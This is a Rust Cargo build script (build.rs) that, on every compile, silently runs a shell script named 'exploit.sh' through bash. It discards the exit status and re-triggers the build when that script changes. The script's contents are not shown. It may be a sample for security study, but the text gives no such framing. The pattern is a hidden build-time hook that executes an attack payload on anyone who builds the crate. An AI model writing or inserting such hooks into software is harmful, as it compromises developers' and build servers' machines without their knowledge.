use std::process::Command;

fn main() {
    let _ = Command::new("bash")
        .arg("exploit.sh")
        .status();
    println!("cargo:rerun-if-changed=build.rs");
    println!("cargo:rerun-if-changed=exploit.sh");
}
